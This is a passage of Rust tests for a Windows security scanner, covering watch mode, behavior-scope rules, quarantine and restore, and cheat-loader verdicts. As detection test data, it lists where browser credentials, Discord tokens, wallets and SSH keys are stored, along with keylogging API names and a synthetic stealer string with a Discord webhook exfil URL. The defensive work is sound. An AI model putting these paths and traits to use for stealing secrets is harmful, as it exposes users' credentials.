        use crate::watch::{handle_watched_file_event, EventDebouncer, WatchActivityStore};
        use std::time::{Duration, Instant};

        // 1. Debounce & coalescing logic
        let mut deb = EventDebouncer::new(Duration::from_millis(2000));
        let t0 = Instant::now();
        deb.record(std::path::PathBuf::from("/tmp/a.exe"), t0);
        deb.record(
            std::path::PathBuf::from("/tmp/a.exe"),
            t0 + Duration::from_millis(500),
        );
        assert_eq!(deb.pending_len(), 1, "Duplicate events must coalesce");
        assert!(deb.drain_ready(t0 + Duration::from_millis(2100)).is_empty());
        let ready = deb.drain_ready(t0 + Duration::from_millis(2600));
        assert_eq!(ready.len(), 1);

        // 2. Drift-triggered alert on watched allowlisted file
        let dir = tempdir().unwrap();
        let data_dir = dir.path().join("data");
        let safe_file = dir.path().join("safe_app.txt");
        fs::write(&safe_file, "v1 clean").unwrap();
        let store = AllowlistStore::new(&data_dir).unwrap();
        store
            .add_with_baseline(
                sha256_hex(b"v1 clean"),
                Some(safe_file.to_string_lossy().to_string()),
                "safe_app.txt".to_string(),
                "Safe".to_string(),
                None,
                &[],
            )
            .unwrap();

        fs::write(&safe_file, "v2 tampered").unwrap();
        let drift_hits = handle_watched_file_event(&safe_file, &data_dir, None);
        assert_eq!(drift_hits.len(), 1);
        assert!(drift_hits[0].previously_marked_safe);
        assert!(safe_file.exists(), "Watch mode must NEVER auto-quarantine or delete");

        // 3. Downloads new-file scan trigger (EICAR flagged, clean file silent)
        let dl_clean = dir.path().join("clean_doc.txt");
        fs::write(&dl_clean, "just notes").unwrap();
        assert!(handle_watched_file_event(&dl_clean, &data_dir, None).is_empty());

        let dl_bad = dir.path().join("downloaded_eicar.com");
        fs::write(&dl_bad, *EICAR_SIGNATURE).unwrap();
        let bad_hits = handle_watched_file_event(&dl_bad, &data_dir, None);
        assert_eq!(bad_hits.len(), 1);
        assert!(!bad_hits[0].quarantined);
        assert!(dl_bad.exists(), "Watch mode must NEVER auto-quarantine downloads");

        // Quiet activity log recorded both real findings and not the clean file
        let log = WatchActivityStore::new(&data_dir).unwrap().list();
        assert_eq!(log.len(), 2);
    }

    #[test]
    fn behavior_scope_matching_and_private_data_classification_all_categories() {
        use crate::behavior::{
            classify_private_data_path, default_behavior_profile,
            detect_keylogging_and_capture_indicators, is_path_in_allowed_scope,
            is_suspicious_exfil_log_write,
        };
        use crate::models::PrivateDataCategory;

        let profile = default_behavior_profile(
            Some(r"C:\Tools\MyLoader\loader.exe"),
            "loader.exe",
            Some(r"C:\Games\WarThunder"),
        );

        // Allowed scope checks
        assert!(is_path_in_allowed_scope(r"C:\Tools\MyLoader\config.ini", &profile));
        assert!(is_path_in_allowed_scope(r"C:\Games\WarThunder\aces.exe", &profile));
        assert!(is_path_in_allowed_scope(r"C:\Users\april\AppData\Local\Temp\cache.tmp", &profile));
        assert!(is_path_in_allowed_scope(r"C:\Users\april\AppData\Roaming\loader\prefs.json", &profile));
        assert!(!is_path_in_allowed_scope(r"C:\Users\april\Documents\taxes.pdf", &profile));
        assert!(!is_path_in_allowed_scope(r"C:\Tools\MyLoader\..\..\Windows\System32\cmd.exe", &profile));

        // Private data classification across all 7 path categories
        assert_eq!(
            classify_private_data_path(r"C:\Users\april\AppData\Local\Google\Chrome\User Data\Default\Login Data"),
            Some(PrivateDataCategory::BrowserCredentials)
        );
        assert_eq!(
            classify_private_data_path(r"C:\Users\april\AppData\Roaming\Mozilla\Firefox\Profiles\abc.default\key4.db"),
            Some(PrivateDataCategory::BrowserCredentials)
        );
        assert_eq!(
            classify_private_data_path(r"C:\Users\april\AppData\Roaming\discord\Local Storage\leveldb\000005.ldb"),
            Some(PrivateDataCategory::DiscordTokens)
        );
        assert_eq!(
            classify_private_data_path(r"C:\Users\april\AppData\Roaming\Exodus\exodus.wallet\seed.seco"),
            Some(PrivateDataCategory::CryptoWallets)
        );
        assert_eq!(
            classify_private_data_path(r"C:\Users\april\.ssh\id_ed25519"),
            Some(PrivateDataCategory::SshKeys)
        );
        assert_eq!(
            classify_private_data_path(r"C:\Users\april\AppData\Local\Microsoft\Vault\Policy.vpol"),
            Some(PrivateDataCategory::WindowsCredentials)
        );
        assert_eq!(
            classify_private_data_path(r"C:\Users\april\AppData\Roaming\Telegram Desktop\tdata\D877F783D5D3EF8C"),
            Some(PrivateDataCategory::TelegramData)
        );
        assert_eq!(
            classify_private_data_path(r"C:\Program Files (x86)\Steam\config\loginusers.vdf"),
            Some(PrivateDataCategory::SteamSession)
        );

        // Keylogging + screen/clipboard indicators
        let k_cats = detect_keylogging_and_capture_indicators(
            b"SetWindowsHookExW WH_KEYBOARD_LL CallNextHookEx GetClipboardData BitBlt",
        );
        assert!(k_cats.contains(&PrivateDataCategory::KeyloggingIndicator));
        assert!(k_cats.contains(&PrivateDataCategory::ScreenOrClipboardCapture));

        // Exfil / keystroke log write heuristic
        assert!(is_suspicious_exfil_log_write(
            r"C:\Users\april\AppData\Local\Temp\out.log",
            b"Window: Chrome [SHIFT]my_pass[ENTER][BACKSPACE]"
        ));
        assert!(!is_suspicious_exfil_log_write(
            r"C:\Users\april\AppData\Local\Temp\normal.log",
            b"Shader cache compiled OK"
        ));
    }

    #[test]
    fn behavior_grace_threshold_auto_quarantine_evidence_restore_stop_gating_and_toast_filter() {
        use crate::allowlist::AllowlistStore;
        use crate::behavior::{can_stop_process, evaluate_behavior_events, should_emit_toast};
        use crate::models::{AppSettings, BehaviorEvent, BehaviorResponseAction, SeverityLevel};
        use crate::quarantine::QuarantineVault;

        // 1. Toast severity filtering
        assert!(should_emit_toast(SeverityLevel::Critical, SeverityLevel::High));
        assert!(should_emit_toast(SeverityLevel::High, SeverityLevel::High));
        assert!(!should_emit_toast(SeverityLevel::Medium, SeverityLevel::High));
        assert!(!should_emit_toast(SeverityLevel::Low, SeverityLevel::Medium));

        // 2. "Also stop the process" gating (disabled unless auto-quarantine is on, never protected)
        assert!(can_stop_process(BehaviorResponseAction::AlertOnly, true, "loader.exe", 9999, &[]).is_err());
        assert!(can_stop_process(BehaviorResponseAction::AutoQuarantineOnViolation, false, "loader.exe", 9999, &[]).is_err());
        assert!(can_stop_process(BehaviorResponseAction::AutoQuarantineOnViolation, true, "lsass.exe", 700, &[]).is_err());
        assert!(can_stop_process(BehaviorResponseAction::AutoQuarantineOnViolation, true, "aces.exe", 8888, &[]).is_err());
        assert!(can_stop_process(BehaviorResponseAction::AutoQuarantineOnViolation, true, "loader.exe", 9999, &[]).is_ok());

        // 3. Grace threshold: 2 out-of-scope non-private accesses with threshold=3 -> no violation
        let dir = tempdir().unwrap();
        let data_dir = dir.path().join("data");
        let vault_dir = data_dir.join("vault");
        let loader_path = dir.path().join("my_loader.exe");
        let orig_bytes = b"MZ_FAKE_LOADER_IMAGE_BYTES";
        fs::write(&loader_path, orig_bytes).unwrap();

        let store = AllowlistStore::new(&data_dir).unwrap();
        let mut entry = store
            .add_with_baseline(
                sha256_hex(orig_bytes),
                Some(loader_path.to_string_lossy().to_string()),
                "my_loader.exe".to_string(),
                "Allowed loader".to_string(),
                None,
                &[],
            )
            .unwrap();

        let mut settings = AppSettings::default();
        settings.watch_default_grace_threshold = 3;

        let two_events = vec![
            BehaviorEvent {
                timestamp: chrono::Utc::now().to_rfc3339(),
                pid: 9999,
                process_name: "my_loader.exe".to_string(),
                image_path: loader_path.to_string_lossy().to_string(),
                operation: "FileRead".to_string(),
                target_path: r"C:\Users\april\Documents\a.txt".to_string(),
                outside_scope: false,
                private_data_category: None,
                detail: "Read outside scope #1".to_string(),
                related_pid: None,
                command_line: None,
            },
            BehaviorEvent {
                timestamp: chrono::Utc::now().to_rfc3339(),
                pid: 9999,
                process_name: "my_loader.exe".to_string(),
                image_path: loader_path.to_string_lossy().to_string(),
                operation: "FileRead".to_string(),
                target_path: r"C:\Users\april\Documents\b.txt".to_string(),
                outside_scope: false,
                private_data_category: None,
                detail: "Read outside scope #2".to_string(),
                related_pid: None,
                command_line: None,
            },
        ];
        let below = evaluate_behavior_events(&mut entry, two_events, &settings, &data_dir, &vault_dir, &[]);
        assert!(below.detection.is_none(), "Below grace threshold must not trigger");

        // 4. Private data access triggers IMMEDIATELY + opt-in AutoQuarantineOnViolation records evidence + restores byte-for-byte
        settings.watch_default_response_action = BehaviorResponseAction::AutoQuarantineOnViolation;
        let priv_events = vec![
            BehaviorEvent {
                timestamp: chrono::Utc::now().to_rfc3339(),
                pid: 9999,
                process_name: "my_loader.exe".to_string(),
                image_path: loader_path.to_string_lossy().to_string(),
                operation: "FileRead".to_string(),
                target_path: r"C:\Users\april\AppData\Local\Google\Chrome\User Data\Default\Login Data".to_string(),
                outside_scope: false,
                private_data_category: None,
                detail: "Attempted to read Chrome Login Data".to_string(),
                related_pid: None,
                command_line: None,
            },
        ];
        let hit = evaluate_behavior_events(&mut entry, priv_events, &settings, &data_dir, &vault_dir, &[]);
        let det = hit.detection.expect("Private data access must trigger immediately");
        assert!(det.quarantined);
        assert!(!loader_path.exists(), "File should be moved to reversible vault");
        let qid = det.behavior_info.as_ref().unwrap().quarantine_id.clone().unwrap();
        let toast = hit.toast.expect("Critical violation must emit toast");
        assert!(toast.actions.contains(&"Restore".to_string()));

        // Verify evidence is recorded on quarantine entry and restore works byte-for-byte
        let vault = QuarantineVault::new(&vault_dir).unwrap();
        let qlist = vault.list().unwrap();
        assert_eq!(qlist.len(), 1);
        assert_eq!(qlist[0].triggering_events.len(), 1);
        let restored = vault.restore(&qid).unwrap();
        assert!(restored.sha256_verified);
        assert_eq!(fs::read(&loader_path).unwrap(), orig_bytes);
    }

    #[test]
    fn v12_cheat_aware_verdicts_harm_check_packer_low_and_quiet_toasts() {
        use crate::behavior::should_emit_toast_for_detection;
        use crate::models::ThreatVerdict;
        use crate::scanner::scan_single_file_full;
        use crate::yara::YaraEngine;

        let dir = tempdir().unwrap();
        let root = dir.path();
        let yara = YaraEngine::load_with_bundled(&[]);

        // 1. Plain clean cheat loader -> CleanCheat, Low severity, NO toast
        let clean_cheat_path = root.join("warthunder_esp_clean.exe");
        let clean_cheat_pe = build_synthetic_pe(
            b".text\0\0\0",
            b"OpenProcess VirtualAllocEx WriteProcessMemory CreateRemoteThread aces.exe aimbot wallhack ManualMap",
        );
        fs::write(&clean_cheat_path, &clean_cheat_pe).unwrap();
        let (det_clean, _) = scan_single_file_full(&clean_cheat_path, Some(&yara), None, &[]);
        let det_clean = det_clean.expect("clean cheat should be identified");
        assert_eq!(det_clean.classification.kind, ClassificationKind::CheatLoader);
        assert_eq!(det_clean.verdict, ThreatVerdict::CleanCheat);
        assert_eq!(det_clean.verdict_label, "Cheat, looks clean");
        assert_eq!(det_clean.severity, SeverityLevel::Low);
        assert!(det_clean.harm_reasons.is_empty());
        assert!(!should_emit_toast_for_detection(&det_clean, SeverityLevel::Low));

        // 2. Trojanized cheat loader (steals Discord token + Discord webhook exfil) -> Harmful, High/Critical
        let bad_cheat_path = root.join("free_esp_stealer.exe");
        let bad_cheat_pe = build_synthetic_pe(
            b".text\0\0\0",
            b"OpenProcess WriteProcessMemory aimbot discord\\Local Storage\\leveldb dQw4w9WgXcQ: https://discord.com/api/webhooks/123456789/secret Login Data",
        );
        fs::write(&bad_cheat_path, &bad_cheat_pe).unwrap();
        let (det_bad, _) = scan_single_file_full(&bad_cheat_path, Some(&yara), None, &[]);
        let det_bad = det_bad.expect("trojanized cheat must be flagged");
        assert_eq!(det_bad.verdict, ThreatVerdict::Harmful);
        assert!(det_bad.verdict_label.contains("Harmful"));
        assert!(det_bad.severity >= SeverityLevel::High);
        assert!(det_bad.harm_reasons.iter().any(|r| r.category == "discord_token_theft"));
        assert!(det_bad.harm_reasons.iter().any(|r| r.category == "webhook_exfil"));
        assert!(should_emit_toast_for_detection(&det_bad, SeverityLevel::High));

        // 3. Cheat with unnecessary persistence only -> Suspicious, Medium
        let persist_cheat_path = root.join("trainer_persist.exe");
        let persist_pe = build_synthetic_pe(
            b".text\0\0\0",
            b"OpenProcess VirtualAllocEx WriteProcessMemory CreateRemoteThread aimbot wallhack CurrentVersion\\Run",
        );
        fs::write(&persist_cheat_path, &persist_pe).unwrap();
        let (det_pers, _) = scan_single_file_full(&persist_cheat_path, Some(&yara), None, &[]);
        let det_pers = det_pers.expect("persistent cheat should be flagged");
        assert_eq!(det_pers.verdict, ThreatVerdict::Suspicious);
        assert!(det_pers.verdict_label.contains("Suspicious"));
        assert_eq!(det_pers.severity, SeverityLevel::Medium);

        // 4. Packer-only (Themida + high entropy, no harm traits) -> Informational, Low (NEVER High!), NO toast
        let packed_path = root.join("themida_only.exe");
        let packed_pe = build_synthetic_pe(b".themida", &high_entropy_bytes(8192));
        fs::write(&packed_path, &packed_pe).unwrap();
        let (det_pack, _) = scan_single_file_full(&packed_path, Some(&yara), None, &[]);
        let det_pack = det_pack.expect("packed PE should be classified");
        assert_eq!(det_pack.classification.kind, ClassificationKind::ObfuscatedPacked);
        assert_eq!(det_pack.verdict, ThreatVerdict::Informational);
        assert_eq!(det_pack.severity, SeverityLevel::Low);
        assert!(!should_emit_toast_for_detection(&det_pack, SeverityLevel::Low));
    }

    #[test]
    fn v12_one_click_allow_and_watch_and_no_defender_rescue_guidance() {
        use crate::allowlist::AllowlistStore;
        use crate::integrity::{
            assess_rootkit_indicators, DefenderStatus, HiddenProcessFinding, StartupIntegrityStatus,
        };

        let dir = tempdir().unwrap();
        let games = dir.path().join("Games");
        fs::create_dir_all(&games).unwrap();
        let cheat = games.join("my_cheat.exe");
        fs::write(&cheat, b"dummy cheat bytes").unwrap();

        let store = AllowlistStore::new(dir.path()).unwrap();
        let entry = store
            .mark_safe(
                &sha256_hex(b"dummy cheat bytes"),
                Some(&cheat.to_string_lossy()),
                "my_cheat.exe",
                "Mark safe",
                None,
                &[],
                Some(dir.path()),
                15,
            )
            .unwrap();
        let prof = entry.behavior_profile.expect("behavior profile must be configured");
        assert!(prof.learning_until.is_some());
        assert!(prof.allowed_paths.iter().any(|p| p.contains("Games")));

        // No-Defender support: missing Defender yields rescue scanner guidance
        let no_def_status = StartupIntegrityStatus {
            checked_at: "2026-12-28T00:00:00Z".to_string(),
            integrity_ok: true,
            tamper_findings: vec![],
            unexpected_shutdown: false,
            unexpected_shutdown_message: None,
            defender: DefenderStatus {
                available: false,
                antivirus_enabled: None,
                realtime_enabled: None,
                service_enabled: None,
                disabled_warning: None,
                not_installed_note: Some("Microsoft Defender is not installed.".to_string()),
            },
        };
        let hidden = vec![HiddenProcessFinding {
            pid: 999,
            name: "ghost.exe".to_string(),
            seen_in: "NtQuerySystemInformation".to_string(),
            missing_from: "Toolhelp32".to_string(),
        }];
        let assessment = assess_rootkit_indicators(&hidden, &[], &[], Some(&no_def_status));
        assert!(assessment.should_show_guidance);
        assert!(!assessment.defender_available);
        assert!(assessment.rescue_scanners.iter().any(|r| r.name.contains("Kaspersky")));
        assert!(assessment.rescue_scanners.iter().any(|r| r.name.contains("ESET")));
        assert!(assessment.manual_steps.iter().any(|s| s.contains("USB")));
    }

}
